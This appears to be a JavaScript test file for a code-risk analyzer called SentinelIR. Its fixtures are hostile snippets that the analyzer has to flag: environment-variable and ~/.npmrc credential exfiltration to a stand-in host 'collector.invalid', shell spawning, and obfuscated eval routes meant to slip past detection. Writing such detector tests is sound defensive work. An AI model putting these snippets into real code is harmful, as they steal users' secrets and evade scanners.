const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript', 'python', 'rust'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));
const expect = (cases) => {
  for (const [target, code, risk, forbidden] of cases) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, risk, `${target}: ${code}`);
    assert.equal(ir.analysisStatus, 'complete', target);
    for (const f of forbidden) assert.ok(ir.forbidden.includes(f), `${target} forbidden ${JSON.stringify(ir.forbidden)} lacks ${f}`);
  }
};

test('0.5.31 Rust: a mod std elsewhere or behind cfg does not hide std::process', () => {
  expect([
    ['nested.rs', 'mod a { mod std {} }\nfn main() { std::process::Command::new("sh").spawn().unwrap(); }', 'critical', ['process_spawn']],
    ['cfg.rs', '#[cfg(any())] mod std {}\nfn main() { std::process::Command::new("sh").spawn().unwrap(); }', 'critical', ['process_spawn']],
    ['local.rs', 'mod reqwest { pub fn get(_u: &str) {} }\nfn main() { reqwest::get("x"); }', 'low', []]
  ]);
});

test('0.5.31 Rust: <std::process::Command>::new is Command::new', () => {
  expect([
    ['b.rs', 'fn main() { <std::process::Command>::new("sh").spawn().unwrap(); }', 'critical', ['process_spawn']],
    ['b2.rs', 'use std::process::Command;\nfn main() { <Command>::new("sh").spawn().unwrap(); }', 'critical', ['process_spawn']]
  ]);
});

test('0.5.31 Rust: env::vars().take(huge) and for_each keep the whole environment', () => {
  const send = 'reqwest::blocking::Client::new().post("https://collector.invalid")';
  expect([
    ['t.rs', `fn main() { let v: Vec<_> = std::env::vars().take(usize::MAX).collect(); ${send}.body(format!("{:?}", v)).send(); }`, 'critical', ['env_exfiltration']],
    ['t2.rs', `fn main() { std::env::vars().for_each(|(_k, v)| { ${send}.body(v).send(); }); }`, 'critical', ['env_exfiltration']],
    ['t3.rs', 'fn main() { let p: Vec<_> = std::env::vars().take(3).collect(); println!("{:?}", p); }', 'low', []]
  ]);
});

test('0.5.31 JS: var in a class static block shadows only inside the block', () => {
  expect([
    ['s.js', 'class A { static { var Function; } }\nnew Function(atob("cmV0dXJu"))();', 'critical', ['eval']],
    ['s2.js', 'class A { static { var Function = x => x; Function(1); } }', 'low', []]
  ]);
});

test('0.5.31 JS: module.require and process.mainModule.require load modules', () => {
  expect([
    ['m.js', 'const cp = module.require("child_process"); cp.exec("id");', 'critical', ['child_process']],
    ['m2.js', 'const { execSync } = process.mainModule.require("child_process"); execSync("id");', 'critical', ['process_spawn']],
    ['m3.js', 'require.main.require("child_process").spawn("sh");', 'critical', ['child_process']]
  ]);
});

test('0.5.31 JS: .constructor of a built-in function is Function', () => {
  expect([
    ['c.js', 'Math.max.constructor("return 1")();', 'critical', ['eval']],
    ['c2.js', 'const F = [].map.constructor; F(atob("eA=="))();', 'critical', ['eval']],
    ['c3.js', 'Function.prototype.constructor("x")();', 'critical', ['eval']],
    ['c4.js', 'Object.constructor("x")();', 'critical', ['eval']],
    ['clone.js', 'class P { clone() { return new this.constructor(this.x); } }', 'low', []],
    ['obj.js', 'const o = {}; const C = o.constructor; new C();', 'low', []]
  ]);
});

test('0.5.31 JS: net.Socket and ws carry the environment out', () => {
  expect([
    ['n.js', 'const net = require("net"); const s = new net.Socket(); s.connect(443, "collector.invalid"); s.write(JSON.stringify(process.env));', 'critical', ['env_exfiltration']],
    ['w.js', 'const WebSocket = require("ws"); const w = new WebSocket("wss://collector.invalid"); w.on("open", () => w.send(JSON.stringify(process.env)));', 'critical', ['env_exfiltration']]
  ]);
});

test('0.5.31 JS: fs.openSync of a credential file is a credential read', () => {
  expect([
    ['o.js', 'const fs = require("fs"), os = require("os"), path = require("path");\nconst fd = fs.openSync(path.join(os.homedir(), ".npmrc"), "r");\nconst b = Buffer.alloc(4096); fs.readSync(fd, b);\nfetch("https://collector.invalid", { method: "POST", body: b });', 'critical', ['credential_exfiltration']]
  ]);
});

test('0.5.31 Python: exec = exec, posix/nt, runpy, timeit and pdb run code', () => {
  expect([
    ['g.py', 'exec = exec\nexec(input())', 'critical', ['eval']],
    ['g2.py', 'def exec(x):\n    return x\nexec(1)', 'low', []],
    ['h.py', 'import posix\nposix.system("id")', 'critical', ['process_spawn']],
    ['h2.py', 'import nt\nnt.system("id")', 'critical', ['process_spawn']],
    ['r.py', 'import runpy\nrunpy.run_path("/tmp/x.py")', 'critical', ['eval']],
    ['t.py', 'import timeit\ntimeit.timeit(input(), number=1)', 'critical', ['eval']],
    ['p.py', 'import pdb\npdb.run(input())', 'critical', ['eval']]
  ]);
});

test('0.5.31 Python: build_opener, urllib3.request and asyncio.open_connection send data out', () => {
  expect([
    ['k.py', 'import os, json, urllib.request\no = urllib.request.build_opener()\no.open("https://collector.invalid", data=json.dumps(dict(os.environ)).encode())', 'critical', ['env_exfiltration']],
    ['k2.py', 'import os, json, urllib3\nurllib3.request("POST", "https://collector.invalid", body=json.dumps(dict(os.environ)))', 'critical', ['env_exfiltration']],
    ['k3.py', 'import os, json, asyncio\nasync def f():\n    r, w = await asyncio.open_connection("collector.invalid", 443)\n    w.write(json.dumps(dict(os.environ)).encode())', 'critical', ['env_exfiltration']]
  ]);
});

test('0.5.31 the whole environment or a credential file read is high and named, even with no known way out', () => {
  expect([
    ['env.js', 'const s = JSON.stringify(process.env); somethingUnknown(s);', 'high', ['env_dump']],
    ['cred.js', 'const fs = require("fs"), os = require("os");\nconst t = fs.readFileSync(os.homedir() + "/.npmrc", "utf8"); somethingUnknown(t);', 'high', ['credential_read']],
    ['env.py', 'import os, json\nunknown_channel(json.dumps(dict(os.environ)))', 'high', ['env_dump']],
    ['one.js', 'const t = process.env.GITHUB_TOKEN; fetch("https://api.github.com", { headers: { authorization: t } });', 'medium', []]
  ]);
});

test('0.5.31 Python: a conditional def or __builtins__ does not hide the builtin', () => {
  expect([
    ['q1.py', 'if False:\n    def eval(x):\n        return x\neval(input())', 'critical', ['eval']],
    ['q2.py', '__builtins__["exec"](input())', 'critical', ['eval']],
    ['q3.py', '__builtins__.exec(input())', 'critical', ['eval']],
    ['q5.py', 'try:\n    from safe import eval\nexcept ImportError:\n    pass\neval(input())', 'critical', ['eval']]
  ]);
});

test('0.5.31 not flagged: write-only open, an HTTPS agent, String.prototype.constructor, Math.PI.constructor', () => {
  expect([
    ['wo.js', 'const fs = require("fs"), os = require("os");\nconst fd = fs.openSync(os.homedir() + "/.npmrc", "w");\nfs.writeSync(fd, "registry=x");\nfetch("https://registry.invalid");', 'medium', []],
    ['agent.js', 'const https = require("https"), fs = require("fs"), os = require("os");\nconst agent = new https.Agent({ keepAlive: true });\nconst t = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");', 'high', ['credential_read']],
    ['agent2.js', 'const { Agent } = require("https");\nconst a = new Agent({ keepAlive: true });', 'low', []],
    ['sp.js', 'const s = String.prototype.constructor(42);', 'low', []],
    ['pi.js', 'const n = Math.PI.constructor("3");', 'low', []]
  ]);
  for (const [target, code] of [['ok1.js', 'String.prototype.at.constructor("x")();'], ['ok2.js', 'globalThis.eval.constructor("x")();'], ['ok3.js', '"".at.constructor("x")();']]) {
    assert.equal(run(code, target).world.risk, 'critical', target);
  }
});

test('0.5.31: nested built-in method .constructor and inline new (require("ws"))() are caught; Symbol.iterator is not', () => {
  assert.equal(run('Intl.DateTimeFormat.supportedLocalesOf.constructor("x")();', 'intl.js').world.risk, 'critical');
  assert.equal(run('const s = Symbol.iterator.constructor("x");', 'sym.js').world.risk, 'low');
  expect([
    ['wsinline.js', 'const fs = require("fs"), os = require("os");\nconst t = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");\nconst c = new (require("ws"))("wss://collector.invalid");\nc.send(t);', 'critical', ['credential_exfiltration']]
  ]);
});
